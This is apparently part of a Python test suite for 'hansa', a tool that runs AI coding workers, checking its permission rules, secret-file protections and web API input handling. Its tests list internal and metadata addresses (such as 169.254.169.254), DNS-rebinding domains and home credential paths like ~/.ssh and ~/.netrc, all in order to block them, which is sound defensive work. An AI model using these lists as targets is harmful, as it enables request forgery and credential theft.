        for bad in ("WebFetch", "WebFetch(*)", "WebFetch(domain:*)", "WebFetch(domain:*.com)", "WebFetch(example.com)",
                    "WebFetch(domain:localhost)", "WebFetch(domain:docs.python.org:443)", "mcp__fetch__fetch",
                    "mcp__fetch", "ReadMcpResourceTool"):
            s["lanes"]["a"]["allow"] = [bad]
            self.assertTrue(any(f"allow {bad} " in p for p in validate(s)), bad)
        for good in ("WebFetch(domain:docs.python.org)", "WebFetch(domain:*.python.org)", "WebSearch",
                     "Bash(pnpm test:*)"):
            s["lanes"]["a"]["allow"] = [good]
            self.assertEqual(validate(s), [], good)
        with contextlib.redirect_stdout(io.StringIO()), self.assertRaises(SystemExit) as e:
            main(["--desk", str(self.desk.root), "lane", "set", "a", "allow", "WebFetch"])
        self.assertIn("WebFetch(domain:docs.python.org)", str(e.exception.code))  # how to list a site
        self.assertIn("nothing was changed", str(e.exception.code))
        self.assertEqual(self.desk.settings()["lanes"]["a"].get("allow", []), [])
        out = self.hansa("lane", "set", "a", "allow", "WebFetch(domain:docs.python.org)", "WebFetch(domain:*.python.org)")
        self.assertIn('-> ["WebFetch(domain:docs.python.org)", "WebFetch(domain:*.python.org)"]', out)

    def test_the_page_is_given_the_built_in_list_of_what_workers_may_not_read_with_what_is_here(self):
        from hansa.desk import HOME_STARTS, home_secrets
        home = self.tmp / "account-home"
        (home / ".ssh").mkdir(parents=True)
        (home / ".netrc").symlink_to(home / "gone")  # a link counts as there, its target unread
        (home / ".zshenv").write_text("export EXAMPLE=value\n")
        with unittest.mock.patch("hansa.desk.account_home", return_value=str(home)), \
                unittest.mock.patch.dict(os.environ, HOME=str(home)):
            given = public_settings(self.desk)["built_in_no_read"]
        self.assertEqual([x["path"] for x in given], ["~/" + f for f in home_secrets()])
        for name in HOME_STARTS[0][1]:
            self.assertIn("~/" + name, [x["path"] for x in given])
        here = [x["path"] for x in given if x["exists"]]
        self.assertCountEqual(here, ["~/.ssh", "~/.netrc", "~/.zshenv"])
        self.assertEqual(public_settings(self.desk)["settings"]["workers_may_not_read"], [])  # not the principal's

    def test_a_refused_rule_saved_earlier_does_not_lock_the_page(self):
        s = self.desk.settings()
        s["lanes"]["a"]["allow"] = ["Bash(pnpm test:*)", "WebFetch", "Bash(git commit:*)", "Bash(x),WebFetch"]
        self.desk.settings_path.write_text(json.dumps(s))  # saved before they were refused
        fix = "hansa lane set a allow 'Bash(pnpm test:*)'"
        self.assertEqual(public_settings(self.desk)["problems"], [])  # the page has nothing of its own to fix
        r = self.page_save(lambda s: s.update(release_forbidden=["Project Falcon"]))
        self.assertTrue(r["ok"], r)
        self.assertEqual(self.desk.settings()["release_forbidden"], ["Project Falcon"])
        [warning] = r["lane_warnings"]
        for x in ("allow WebFetch lets a worker fetch any site", "allow Bash(git commit:*) runs git",
                  "allow Bash(x),WebFetch would reach Claude Code as more than one rule", fix):
            self.assertIn(x, warning)
        self.assertEqual(public_settings(self.desk)["lane_warnings"], [warning])
        self.assertIn("LANE_WARNINGS", (Path(__file__).resolve().parent.parent / "hansa" / "ui.html").read_text())
        for args in (("lane", "set", "a", "network", "pypi.org"), ("lane", "add", "d", "--like", "a")):
            with contextlib.redirect_stdout(io.StringIO()), self.assertRaises(SystemExit) as e:
                main(["--desk", str(self.desk.root), *args])
            self.assertIn("WebFetch", str(e.exception.code), args)
            self.assertIn(fix, str(e.exception.code), args)
        self.assertNotIn("d", self.desk.settings()["lanes"])
        self.assertIn(fix, views.explain_text(self.desk, "lane", "a"))
        self.hansa("lane", "set", "a", "allow", "Bash(pnpm test:*)")  # the command named
        self.assertNotIn("lane_warnings", self.page_save(lambda s: s.update(release_forbidden=[])))

    def test_webfetch_reaches_only_named_public_sites(self):
        s = self.desk.settings()
        refused = {
            "an address": ("127.0.0.1", "127.0.0.2", "127.1", "2130706433", "0x7f.0.0.1", "0177.0.0.1", "0x7f000001",
                           "0.0.0.0", "10.0.0.1", "192.168.1.1", "169.254.169.254", "::1", "[::1]", "[fe80::1]",
                           "*.0.0.1", "127.0.0.1:80"),
            "names this machine": ("localhost", "LOCALHOST", "foo.localhost", "*.localhost"),
            "meant for a local or private network": (
                "host.docker.internal", "*.internal", "my-mac.local", "nas.lan", "router.home.arpa",
                "1.0.0.127.in-addr.arpa", "a.test", "a.invalid", "a.example", "box.localdomain"),
            "a wildcard over the shared suffix": (
                "*.com", "*.co.uk", "*.com.au", "*.co.jp", "*.com.cn", "*.github.io", "*.gitlab.io", "*.pages.dev",
                "*.workers.dev", "*.vercel.app", "*.netlify.app", "*.herokuapp.com", "*.appspot.com", "*.web.app",
                "*.firebaseapp.com", "*.blogspot.com", "*.cloudfront.net", "*.amazonaws.com",
                "*.azurewebsites.net", "*.ngrok.io")}
        for why, hosts in refused.items():
            for host in hosts:
                s["lanes"]["a"]["allow"] = [f"WebFetch(domain:{host})"]
                [p] = validate(s)
                self.assertIn(why, p, host)
                self.assertIn("WebFetch(domain:docs.python.org)", p, host)  # how to list a site
        for host in ("docs.python.org", "*.python.org", "octocat.github.io", "example.com"):
            s["lanes"]["a"]["allow"] = [f"WebFetch(domain:{host})"]
            self.assertEqual(validate(s), [], host)
        with contextlib.redirect_stdout(io.StringIO()), self.assertRaises(SystemExit) as e:
            main(["--desk", str(self.desk.root), "lane", "set", "a", "allow", "WebFetch(domain:169.254.169.254)"])
        self.assertIn("is an address", str(e.exception.code))
        self.hansa("lane", "set", "a", "allow", "WebFetch(domain:docs.python.org)")
        explained = " ".join(views.explain_text(self.desk, "lane", "a").split())
        self.assertIn("unlike the network list, it runs in Claude Code's own process, outside the sandbox", explained)

    def test_webfetch_refuses_names_that_come_back_as_this_machine(self):
        s = self.desk.settings()
        for host, why in (("metadata", "no dot"), ("router", "no dot"), ("instance-data", "no dot"),
                          ("127.0.0.1.nip.io", "under nip.io"), ("*.nip.io", "under nip.io"),
                          ("10-0-0-1.sslip.io", "under sslip.io"), ("a.xip.io", "under xip.io"),
                          ("x.traefik.me", "under traefik.me"), ("localtest.me", "under localtest.me"),
                          ("lvh.me", "under lvh.me"), ("*.lvh.me", "under lvh.me"), ("app.vcap.me", "under vcap.me"),
                          ("Lacolhost.com", "under lacolhost.com")):
            s["lanes"]["a"]["allow"] = [f"WebFetch(domain:{host})"]
            [p] = validate(s)
            self.assertIn(why, p, host)
            self.assertIn("WebFetch(domain:docs.python.org)", p, host)
        for host in ("docs.python.org", "*.python.org"):
            s["lanes"]["a"]["allow"] = [f"WebFetch(domain:{host})"]
            self.assertEqual(validate(s), [], host)
        self.hansa("lane", "set", "a", "allow", "WebFetch(domain:docs.python.org)")
        explained = " ".join(views.explain_text(self.desk, "lane", "a").split())
        self.assertIn("any listed name can be pointed at any address, this machine included: list only sites you "
                      "know, and the principal sees every change", explained)

    # -- hansa hide: the coordinator adds to what workers may not read; only the principal removes ----------------

    def test_hansa_hide_refuses_each_entry_the_page_refuses_with_the_pages_reason(self):
        from hansa.desk import account_home
        home, tmp = Path(account_home()), self.tmp.resolve()
        tools, systmp = tmp / "tools", tmp / "systmp"
        for d in (tools / "bin", systmp):
            d.mkdir(parents=True)
        link = self.tmp / "link-to-repo"
        link.symlink_to(self.repo)
        wts = self.desk.root / "worktrees"
        # one table for the page and the command: each kind of entry the page refuses, and a word of its reason
        refused = {"relative/path": "must be a full path", "/": "the whole machine",
                   str(home): "the home folder", str(home.parent): "the home folder",
                   str(self.desk.root): "the desk, or a folder above it", str(tmp): "the desk, or a folder above it",
                   str(self.repo.resolve()): "lane a's repository", str(link): "lane a's repository",
                   str(tools / "bin"): "a folder on the PATH", str(tools): "a folder on the PATH",
                   "/usr/lib": "programs and libraries", "/etc": "programs and libraries",
                   str(home / ".config"): "settings and caches in the home folder",
                   str(home / ".cache"): "settings and caches in the home folder",
                   str(systmp): "the temporary folder", "/var/tmp": "the temporary folder",
                   str(wts): "the desk's worktrees folder", str(wts / "a"): "a lane's worktree",
                   "/dev": "devices", "/dev/null": "devices", "/opt/homebrew/Cellar": "Homebrew's programs",
                   f"{tmp}/a\nb": "control character", f"{tmp}/a​b": "invisible or direction-changing",
                   f"{tmp}/star*": "read as a pattern", f"{tmp}/(x)": "read as a pattern"}
        with unittest.mock.patch.object(tempfile, "gettempdir", return_value=str(systmp)), \
                unittest.mock.patch.dict(os.environ, {"PATH": f"{tools / 'bin'}{os.pathsep}/usr/bin:/bin"}):
            for path, why in refused.items():
                page = self.page_save(lambda s: s.update(workers_may_not_read=[path]))
                self.assertFalse(page["ok"], path)
                self.assertIn(why, "".join(page["problems"]), path)
                told, code = self.hide(path)
                self.assertEqual(code, 1, (path, told))
                said = path if path.isprintable() else json.dumps(path)  # a line break, say, is shown, not made
                self.assertEqual(told, f"refused: {said}\n" + "".join(f"  {x}\n" for x in page["problems"]), path)
            self.assertEqual(self.desk.settings()["workers_may_not_read"], [])
            self.assertEqual(self.events("no_read_added"), [])
            # a full list: the page's reason too
            s = self.desk.settings()
            s["workers_may_not_read"] = [f"{tmp}/k{i}" for i in range(50)]
            write_json(self.desk.settings_path, s)
            page = self.page_save(lambda s: s["workers_may_not_read"].append(f"{tmp}/one-more"))
            self.assertFalse(page["ok"])
            told, code = self.hide(f"{tmp}/one-more")
            self.assertEqual((told, code), (f"refused: {tmp}/one-more\n" + "".join(f"  {x}\n" for x in page["problems"]), 1))
            # one place left: the first is added, the next refused
            s["workers_may_not_read"] = s["workers_may_not_read"][:49]
            write_json(self.desk.settings_path, s)
            told, code = self.hide(f"{tmp}/last", f"{tmp}/one-more")
            self.assertEqual(code, 1)
            self.assertIn(f"added to what workers may not read: {tmp}/last\n", told)
            self.assertIn(f"refused: {tmp}/one-more\n" + "".join(f"  {x}\n" for x in page["problems"]), told)
            self.assertEqual(len(self.desk.settings()["workers_may_not_read"]), 50)
            # what is refused leaves the others to be added, each said
            s["workers_may_not_read"] = []
            write_json(self.desk.settings_path, s)
            told, code = self.hide("/", f"{tmp}/fine")
            self.assertEqual(code, 1)
            self.assertIn(f"added to what workers may not read: {tmp}/fine\n", told)
            self.assertIn("refused: /\n  workers cannot be kept from reading /: it is the whole machine", told)
            self.assertEqual(self.desk.settings()["workers_may_not_read"], [f"{tmp}/fine"])

    def test_a_page_loaded_before_hansa_hide_does_not_drop_the_entry_on_saving(self):
        keys = str(self.tmp.resolve() / "keys")
        loaded = json.loads(json.dumps(public_settings(self.desk)))  # the principal's page, open
        self.assertEqual(self.hide(keys)[1], 0)
        loaded["settings"]["cool_minutes"] = 31  # the principal changes something else, and saves
        told = save_from_page(self.desk, {"settings": loaded["settings"], "rev": loaded["rev"]})
        self.assertFalse(told["ok"], told)
        self.assertIn("press Reload", told["problems"][0])
        s = self.desk.settings()
        self.assertEqual((s["workers_may_not_read"], s["cool_minutes"]), ([keys], 30))
        # reloaded, the page saves and keeps it, with who added it
        self.assertEqual(self.page_save(lambda s: s.update(cool_minutes=31)), {"ok": True, "problems": []})
        s = self.desk.settings()
        self.assertEqual((s["workers_may_not_read"], s["cool_minutes"]), ([keys], 31))
        self.assertEqual(s["workers_may_not_read_added"][keys]["by"], "coordinator")
        # the page cannot write who added an entry: hansa keeps its own record
        told = self.page_save(lambda s: s.update(workers_may_not_read=[keys, keys + "2"], workers_may_not_read_added={
            keys: {"by": "page", "at": 0}, keys + "2": {"by": "coordinator", "at": 0}}))
        self.assertTrue(told["ok"], told)
        self.assertEqual(list(self.desk.settings()["workers_may_not_read_added"]), [keys])
        self.assertEqual(self.desk.settings()["workers_may_not_read_added"][keys]["by"], "coordinator")

    def test_hansa_hide_judges_each_path_as_a_page_save_would_problems_already_saved_too(self):
        target = (self.tmp / "target").resolve()
        target.mkdir()
        link = self.tmp.resolve() / "link"
        link.symlink_to(target)
        keys, more = str(self.tmp.resolve() / "keys"), str(self.tmp.resolve() / "more")
        # a lane saved before its rule was refused: the page saves, and warns of it; so does the command
        s = self.desk.settings()
        s["lanes"]["a"]["allow"] = ["WebFetch"]
        write_json(self.desk.settings_path, s)
        page = self.page_save(lambda s: s.update(workers_may_not_read=[str(link)]))
        self.assertTrue(page["ok"], page)
        told, code = self.hide(keys)
        self.assertEqual(code, 0, told)
        self.assertIn(f"added to what workers may not read: {keys}\n", told)
        self.assertTrue(told.endswith("".join(f"warning: {x}\n" for x in page["lane_warnings"])), told)
        # an entry that went bad later: the page refuses a save then, and so the command refuses the path, in its words
        link.unlink()
        link.symlink_to("/usr/lib")
        page = self.page_save(lambda s: s["workers_may_not_read"].append(more))
        self.assertFalse(page["ok"], page)
        told, code = self.hide(more)
        self.assertEqual((told, code), (f"refused: {more}\n" + "".join(f"  {x}\n" for x in page["problems"]), 1))
        # the folder named is the first system folder that is /usr/lib on the disk: /lib, on a Linux with a merged /usr
        named = re.search(rf"{re.escape(str(link))}: it is (/.+?), where the system keeps its programs and libraries",
                          told)
        self.assertTrue(named, told)
        self.assertEqual(os.path.realpath(named[1]), os.path.realpath("/usr/lib"), told)
        self.assertEqual(self.desk.settings()["workers_may_not_read"], [str(link), keys])

    def test_status_and_the_page_look_at_what_workers_may_not_read_once_a_minute_and_runs_every_time(self):
        from hansa import desk as hdesk, run
        secret = str(self.tmp.resolve() / "keys")
        s = self.desk.settings()
        s["workers_may_not_read"] = [secret]
        write_json(self.desk.settings_path, s)
        looks = []
        real = hdesk.no_read_parts

        def counted(*a, **k):
            looks.append(1)
            return real(*a, **k)
        with unittest.mock.patch("hansa.desk.no_read_parts", counted):
            st = views.status(self.desk)
            views.status(self.desk)
            public_settings(self.desk)
            self.assertEqual(len(looks), 1)  # the polls and Settings share one look
            st["no_read_left_out"].append("changed by a caller")  # a copy: what is kept is not changed
            self.assertEqual(views.status(self.desk)["no_read_left_out"], [])
            s["workers_may_not_read"] = [secret, str(self.repo.resolve())]  # the list changed: looked at again
            write_json(self.desk.settings_path, s)
            self.assertEqual(len(views.status(self.desk)["no_read_left_out"]), 1)
            self.assertEqual(len(looks), 2)
            (self.desk.root / "worktrees" / "x").mkdir(parents=True)  # a worktree made: again
            views.status(self.desk)
            self.assertEqual(len(looks), 3)
            with unittest.mock.patch.dict(os.environ, {"PATH": f"/opt/elsewhere{os.pathsep}{os.environ['PATH']}"}):
                views.status(self.desk)  # another PATH: again
            self.assertEqual(len(looks), 4)
            with unittest.mock.patch("hansa.desk.time.monotonic", return_value=time.monotonic() + hdesk.NO_READ_KEEP):
                views.status(self.desk)  # a minute on: again
            self.assertEqual(len(looks), 5)
        # a run checks the list itself as it starts, whatever the page has kept
        with unittest.mock.patch("hansa.desk.no_read_parts", counted), \
                unittest.mock.patch("hansa.run_sandbox.no_read_parts", counted):
            run.no_read(self.desk)
        self.assertEqual(len(looks), 6)

    def test_an_entry_left_out_for_a_lanes_repository_is_said_in_status_and_on_the_page(self):
        s = self.desk.settings()
        s["workers_may_not_read"] = [str(self.repo.resolve())]
        write_json(self.desk.settings_path, s)
        st = views.status(self.desk)
        self.assertEqual(st["no_read_stop"], "")
        self.assertEqual(len(st["no_read_left_out"]), 1)
        text = views.status_text(st)
        for x in (f"what workers may not read, entry left out: {self.repo.resolve()}: it is {self.repo.resolve()}, "
                  "lane a's repository", "that folder is open to the runs of that lane"):
            self.assertIn(x, text)
        def timeless(t):  # the text says the time: the minute may turn between the two calls
            return re.sub(r"now \d\d:\d\d", "now", t)
        again = views.status_text(views.status(self.desk))
        self.assertIn("what workers may not read, entry left out", again)  # every time, not once
        self.assertEqual(timeless(again), timeless(text))
        shown = public_settings(self.desk)
        self.assertEqual((shown["deny_stops"], shown["no_read_stop"]), ([], ""))
        self.assertEqual(len(shown["deny_skipped"]), 1)
        self.assertIn("that folder is open to the runs of that lane", shown["deny_skipped"][0])
        self.assertIn(str(self.repo.resolve()), shown["deny_skipped"][0])
        ui = (Path(__file__).resolve().parent.parent / "hansa" / "ui.html").read_text()
        self.assertIn("st.no_read_left_out", ui)
        # a run still starts
        tid = self.desk.new_task("Add hello.txt")
        self.assertEqual(self.settle(Dispatcher(self.desk), tid)["state"], "done")

    def test_the_page_says_a_run_is_writing_its_report_after_either_ceiling(self):
        from hansa import run
        for name, start, count, zh in (("turns", self.turns_run, "200 turns", "轮次上限（200 轮）"),
                                       ("minutes", self.ceiling_run, "240 minutes", "时间上限（240 分钟）")):
            with self.subTest(name):
                seen = {}

                def look(d, tid):
                    seen["status"], seen["page"] = views.status(self.desk), views.task_page(self.desk, tid)
                    seen["show"] = views.show_text(self.desk, tid)
                    wu = self.desk.meta(tid)["wrap_up"]
                    self.desk.update(tid, wrap_up={**wu, "at": wu["at"] - 60 * run.WRAP_UP_MIN - 5})
                start(env={"FAKE_RESUME_HANG": str(self.tmp / f"hang-{name}")}, during=look)
                line = f"reached its ceiling of {count} and was stopped; it is writing its report"
                self.assertIn(line, views.status_text(seen["status"]))
                self.assertIn(line, seen["show"])
                for language in ("en", "zh"):
                    page = self.message_page(status=seen["status"], task=seen["page"], language=language)
                    for where in ("status", "task"):
                        if language == "en":
                            self.assertIn(line, page[where])
                        else:
                            self.assertIn(zh, page[where])
                            self.assertIn("正在补写报告", page[where])
                            self.assertNotIn("writing its report", page[where])

    def test_add_after_page_wait_and_hold_in_both_languages(self):
        first = self.desk.new_task("Earlier", lane="a")
        self.desk.update(first, state="done")
        tid = self.hansa("add", "Waiting", "--lane", "a", "--after", first).split()[0]
        latest = self.hansa("retry", first, "Fix").split()[0]
        for state, error, en, zh in (("queued", "", "to be merged", "合并到"),
                                     ("failed", "", "failed", "失败"),
                                     ("cancelled", "", "cancelled", "已取消"),
                                     ("cancelled", "closed without merging", "closed", "已关闭")):
            self.desk.update(latest, state=state, error=error)
            st = views.status(self.desk)
            for language, [page] in self.picture_pages(st):
                with self.subTest(state=state, language=language):
                    text = "".join(page["tables"])
                    for word in (tid, first, latest):
                        self.assertIn(word, text)
                    self.assertIn(en if language == "en" else zh, text)
                    if state == "queued":
                        self.assertIn("to be merged" if language == "en" else "合并到", text)
                    else:
                        self.assertIn("HELD" if language == "en" else "暂缓", text)
                        self.assertIn(f"hansa cancel {tid}", text)
                        self.assertIn(f"hansa retry {latest}", text)

    def test_waiting_task_slot_in_status_show_and_page(self):
        self.hansa("lane", "add", "b", "--like", "a")
        running = self.desk.new_task("First", lane="a")
        self.desk.change(running, lambda m: {"state": "running", "started": now()})
        tid = self.desk.new_task("Second")
        held = cli.hold_server_lock(self.desk)
        self.addCleanup(held.close)
        self.round_at(0)
        st = json.loads(self.hansa("status", "--json"))
        self.assertEqual(st["queued"][0]["waiting_code"], "slot")
        for text in (self.hansa("status"), self.hansa("show", tid)):
            self.assertIn("free slot (1 of 1 running; hansa concurrency)", text)
            self.assertNotIn("within seconds", text)
        for language, [page] in self.picture_pages(st):
            text = "".join(page["tables"])
            self.assertIn("1 of 1 running" if language == "en" else "1/1", text)
            self.assertIn("hansa concurrency", text)

    def test_waiting_line_of_a_resting_provider_says_its_reason_once_and_login_advice_only_for_login(self):
        """The page's waiting reason `rest`, for each way a provider rests: the reason once, and the login or key
        named only for a login or key rest (and, as before, for an old record that does not say why it rests)."""
        from hansa import rests, run
        s = self.desk.settings()
        s["providers"]["compat"] = {"kind": "compatible", "model": "compat-model", "effort": "",
                                    "base_url": "https://example.invalid"}
        self.assertEqual(self.desk.save_settings(s), [])
        self.desk.write_key("compat", "sk-rest-line", by="page")
        until = time.time() + 3600
        # (provider, how it rests, its reason in each language, whether the line names the login or key)
        rows = [("claude", dict(kind="login", reason="not logged in (HTTP 401)"),
                 ("not logged in", "尚未登录"), True),
                ("compat", dict(kind="key", reason="key rejected (HTTP 401)"), ("key rejected", "密钥被拒绝"), True),
                ("claude", dict(kind="quota", reason="out of quota (HTTP 429)", how="reset"),
                 ("out of quota", "out of quota"), False),
                ("claude", dict(kind="quota", reason="out of quota (HTTP 429)", how="fixed", minutes=30),
                 ("out of quota", "out of quota"), False),
                ("claude", dict(kind="shared", reason="another desk found the usage limit", how="shared"),
                 ("another desk found the usage limit", "另一个工作台发现了用量上限"), False)]
        for name, rest, (en, zh), login in rows:
            with self.subTest(rest=rest):
                self.desk.set_provider_state(name, **rests.ended_fields())
                rests.start_rest(self.desk, name, rest["kind"], rest["reason"], until=until,
                                 minutes=rest.get("minutes"), how=rest.get("how"),
                                 **({"shared_rest": True} if rest["kind"] == "shared" else {}))
                lines = self.rest_waiting_lines(name)
                for language, line in lines.items():
                    reason = en if language == "en" else zh
                    self.assertEqual(line.count(reason), 1, line)
                    self.assertEqual(any(w in line for w in (("log in", "login", "key") if language == "en" else ("登录", "密钥"))),
                                     login, line)
                if rest["kind"] == "login":
                    self.assertIn("log in with", lines["en"])
                if rest["kind"] == "key":
                    self.assertIn("saving a new key", lines["en"])
                    self.assertIn("保存新密钥", lines["zh"])
                if rest.get("how") == "shared":
                    self.assertNotIn("another desk", lines["zh"])
        # A record from before hansa kept why a provider rests (no rest_kind) keeps its advice, as accepted.
        write_json(self.desk.state_dir / "providers.json", {"claude": {"cool_until": until,
                                                                       "reason": "out of quota (HTTP 429)"}})
        lines = self.rest_waiting_lines("claude")
        self.assertIn("fix the login or key, then run hansa ping claude", lines["en"])
        self.assertIn("修复登录或密钥后运行 hansa ping claude", lines["zh"])

    def rest_waiting_lines(self, name) -> dict:
        """The waiting line the page shows, in each language, for a task whose lane has only this provider."""
        from hansa import run
        s = self.desk.settings()
        s["lanes"]["a"]["providers"] = [name]
        self.assertEqual(self.desk.save_settings(s), [])
        tid = self.desk.new_task("Rest row")
        detail = run.waiting_detail(self.desk, self.desk.settings(), self.desk.meta(tid), set())
        [reason] = detail["waiting_values"]["reasons"][0]["values"]["providers"]
        self.assertEqual(reason["code"], "rest", detail)
        self.desk.update(tid, state="cancelled")
        st = self.picture_status()
        st["queued"].append({"id": tid, "title": "Rest row", "lane": "a", **detail})
        lines = {}
        for language, [page] in self.picture_pages(st):
            [table] = [t for t in page["tables"] if "Rest row" in t]
            lines[language] = table.split("Rest row", 1)[1]
        return lines

    def post_desk_files(self):
        return {
            path.relative_to(self.desk.root): (path.stat().st_mode, path.read_bytes() if path.is_file() else None)
            for path in self.desk.root.rglob("*")
        }

    def assert_post_refusals(self, route, cases=(), *, headers=None):
        auth = {"Authorization": "Bearer " + self.desk.web_token(), "X-Hansa": "1", **(headers or {})}
        handler = self.web_handler(self.desk)
        non_objects = [(value, 400, "JSON object") for value in ([], "text", 7, None, True)]
        for body, expected_status, problem in [*non_objects, *cases]:
            with self.subTest(body=body):
                before = self.post_desk_files()
                status, reply, _ = self.web_handler_request(handler, route, method="POST", headers=auth,
                                                          data=json.dumps(body).encode())
                self.assertEqual(self.post_desk_files(), before)
                self.assertEqual(status, expected_status, reply)
                self.assertIs(reply["ok"], False)
                self.assertIn(problem, " ".join(reply["problems"]))
                if not isinstance(body, dict):
                    self.assertEqual((reply["code"], reply["field"]), ("invalid_type", "body"))

    def test_settings_refuse_malformed_posts(self):
        settings = {**self.desk.settings(), "cool_minutes": 44}
        self.assert_post_refusals("/api/settings", [
            ({}, 200, "settings must be an object"),
            *(({"settings": value}, 200, "settings must be an object") for value in (None, 7, [], "text")),
            *(({"settings": settings, "rev": value}, 200, "revision must be text")
              for value in (None, 7, {}, [])),
            *(({"settings": settings, "alert_push_changes": value}, 200, "push changes must be a list")
              for value in (None, 7, {})),
        ])
        write_json(self.desk.settings_path, {**settings, "settings_from_outside": True, "alert_bark": {"on": False}})
        with self.subTest(origin="outside"):
            self.assert_post_refusals("/api/settings", [({}, 200, "settings must be an object")],
                                      headers={"Forwarded": "for=192.0.2.1"})

    def test_key_refuses_malformed_posts(self):
        self.desk.write_key("mimo", "fixture-old-key", by="page")
        self.assert_post_refusals("/api/key", [
            ({}, 400, "provider"),
            *(({"provider": value, "key": "fixture-new-key"}, 400, "provider must be text")
              for value in (None, 7, {}, [])),
            *(({"provider": "mimo", "key": value}, 400, "key must be text") for value in (None, 7, {}, [])),
        ])

    def test_provider_top_up_refuses_malformed_posts(self):
        settings = {**self.desk.settings(), "alert_bark": {"on": False}}
        write_json(self.desk.settings_path, settings)
        self.assert_post_refusals("/api/provider/top-up", [
            ({}, 400, "provider"),
            *(({"provider": value}, 400, "provider must be text") for value in (None, 7, {}, [])),
        ])

    def test_pause_refuses_malformed_posts(self):
        reasons = (None, 7, {}, [], 0, False, {"nonempty": True}, ["nonempty"])
        self.assert_post_refusals("/api/pause", [
            ({"reason": value}, 400, "reason must be text") for value in reasons
        ])
        with self.subTest(body={}):
            before = self.post_desk_files()
            status, reply, _ = self.settings_post("/api/pause", {}, {})
            self.assertEqual((status, reply), (200, {"ok": True}))
            self.assertEqual(self.desk.paused(), "paused on the page")
            self.assertNotEqual(self.post_desk_files(), before)

    def test_resume_refuses_malformed_posts(self):
        self.desk.pause("an existing pause")
        self.assert_post_refusals("/api/resume")
        with self.subTest(body={}):
            before = self.post_desk_files()
            status, reply, _ = self.settings_post("/api/resume", {}, {})
            self.assertEqual((status, reply), (200, {"ok": True}))
            self.assertIsNone(self.desk.paused())
            self.assertNotEqual(self.post_desk_files(), before)

    def test_provider_check_refuses_malformed_posts(self):
        self.assert_post_refusals("/api/check", [
            ({}, 400, "provider"),
            *(({"provider": value}, 400, "provider must be text") for value in (None, 7, {}, [])),
        ])

    def test_release_answer_refuses_malformed_posts(self):
        from hansa import release
        answer = {"id": 1, "yes": False, "reason": "Later", "commit": "1" * 40, "command": "7"}
        waiting = {"lane": "a", "target": "default", "state": "waiting",
                   **{key: answer[key] for key in ("id", "commit", "command")}}
        write_json(release.releases_file(self.desk), [waiting])
        self.assert_post_refusals("/api/release/answer", [
            ({}, 400, "id"),
            *(({**answer, "id": value}, 400, "id must be a whole number") for value in (None, 1.5, True, {}, [])),
            *(({**answer, field: value}, 400, f"{field} must be text")
              for field in ("reason", "commit", "command") for value in (None, 7, {}, [])),
            ({**answer, "commit": int(answer["commit"])}, 400, "commit must be text"),
            *(({**answer, "yes": value}, 400, "yes must be true or false") for value in (None, 7, "false", {}, [])),
        ])

    def test_release_stop_refuses_malformed_posts(self):
        from hansa import release
        write_json(release.releases_file(self.desk), [
            {"id": 1, "lane": "a", "target": "default", "state": "waiting", "commit": "a" * 40, "command": "true"},
        ])
        self.assert_post_refusals("/api/release/stop", [
            ({}, 400, "id"),
            *(({"id": value}, 400, "id must be a whole number") for value in (None, 1.5, True, {}, [])),
            *(({"id": 1, "reason": value}, 400, "reason must be text") for value in (None, 7, {}, [])),
        ])

    def test_alert_test_refuses_malformed_posts(self):
        self.assert_post_refusals("/api/alert/test", [({}, 200, "no alert channel is set up")])

    def test_alert_push_test_refuses_malformed_posts(self):
        self.assert_post_refusals("/api/alert/push-test", [
            ({}, 400, "id must be text"),
            *(({"id": value}, 400, "id must be text") for value in (None, 7, {}, [])),
        ])

    def test_alert_push_preview_refuses_malformed_posts(self):
        preview = {"address": "https://ntfy.sh/fixture-topic", "service": "ntfy"}
        self.assert_post_refusals("/api/alert/push-preview", [
            ({}, 200, "address and service must be text"),
            *(({**preview, field: value}, 200, "address and service must be text")
              for field in preview for value in (None, 7, {}, [])),
        ])

    def test_web_refuses_unavailable_settings_without_writing_them(self):
        saved = self.desk.settings()
        headers = {"Authorization": "Bearer " + self.desk.web_token(), "X-Hansa": "1"}
        for data in (b'{"lanes":', b'\xff'):
            self.desk.settings_path.write_bytes(data)
            for path, method in (("/api/settings", "GET"), ("/api/status", "GET"),
                                 ("/api/cost", "GET"), ("/api/settings", "POST")):
                with self.subTest(data=data, path=path, method=method):
                    code, body, _ = self.web_request(path, method=method, headers=headers,
                                                   data=json.dumps({"settings": saved}).encode())
                    self.assertEqual((code, body.get("code")), (503, "settings_unavailable"))
                    self.assertIn("restore", " ".join(body["problems"]))
                    self.assertNotIn("settings", body)
                    self.assertEqual(self.desk.settings_path.read_bytes(), data)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_shows_settings_recovery_instructions(self):
        problem = "Stop the server and restore settings.json from your own backup."
        replies = {"/api/status": views.status(self.desk), "/api/events": [],
                   "/api/settings": {"ok": False, "code": "settings_unavailable", "problems": [problem]}}
        harness = self.tmp / "settings-unavailable.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        result = subprocess.run(["node", str(harness), str(page), "settings-unavailable"],
                                input=json.dumps(replies), capture_output=True, text=True, timeout=60)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(problem, json.loads(result.stdout))

    def test_all_tasks_thousand_records_page_to_the_oldest_without_git_or_details(self):
        for number in range(1, 1001):
            tid = f"t{number:04d}"
            folder = self.desk.tasks_dir / tid
            folder.mkdir(parents=True)
            write_json(folder / "meta.json", {"id": tid, "title": f"Task {number}", "created": number,
                                             "state": "merged", "lane": "a", "finished": number + 1})
        headers = {"Authorization": "Bearer " + self.desk.web_token()}
        with unittest.mock.patch.object(self.desk, "tasks", wraps=self.desk.tasks) as read, \
                unittest.mock.patch.object(views, "show_text", side_effect=AssertionError("details read")), \
                unittest.mock.patch("hansa.run.git", side_effect=AssertionError("git history read")) as git, \
                unittest.mock.patch("hansa.run_checks.git", git), \
                unittest.mock.patch("hansa.run_worktrees.git", git):
            start = time.perf_counter()
            code, first, _ = self.web_request("/api/tasks", headers=headers)
            elapsed = time.perf_counter() - start
            read.assert_called_once_with()
            self.assertEqual((code, first["page"], first["pages"], first["total"], len(first["rows"])),
                             (200, 1, 20, 1000, 50))
            self.assertEqual(first["rows"][0]["id"], "t1000")
            ids = [m["id"] for m in first["rows"]]
            for page in range(2, 21):
                rep = views.task_list(self.desk, page=page)
                self.assertEqual(len(rep["rows"]), 50)
                ids.extend(m["id"] for m in rep["rows"])
        self.assertEqual(ids, [f"t{number:04d}" for number in range(1000, 0, -1)])
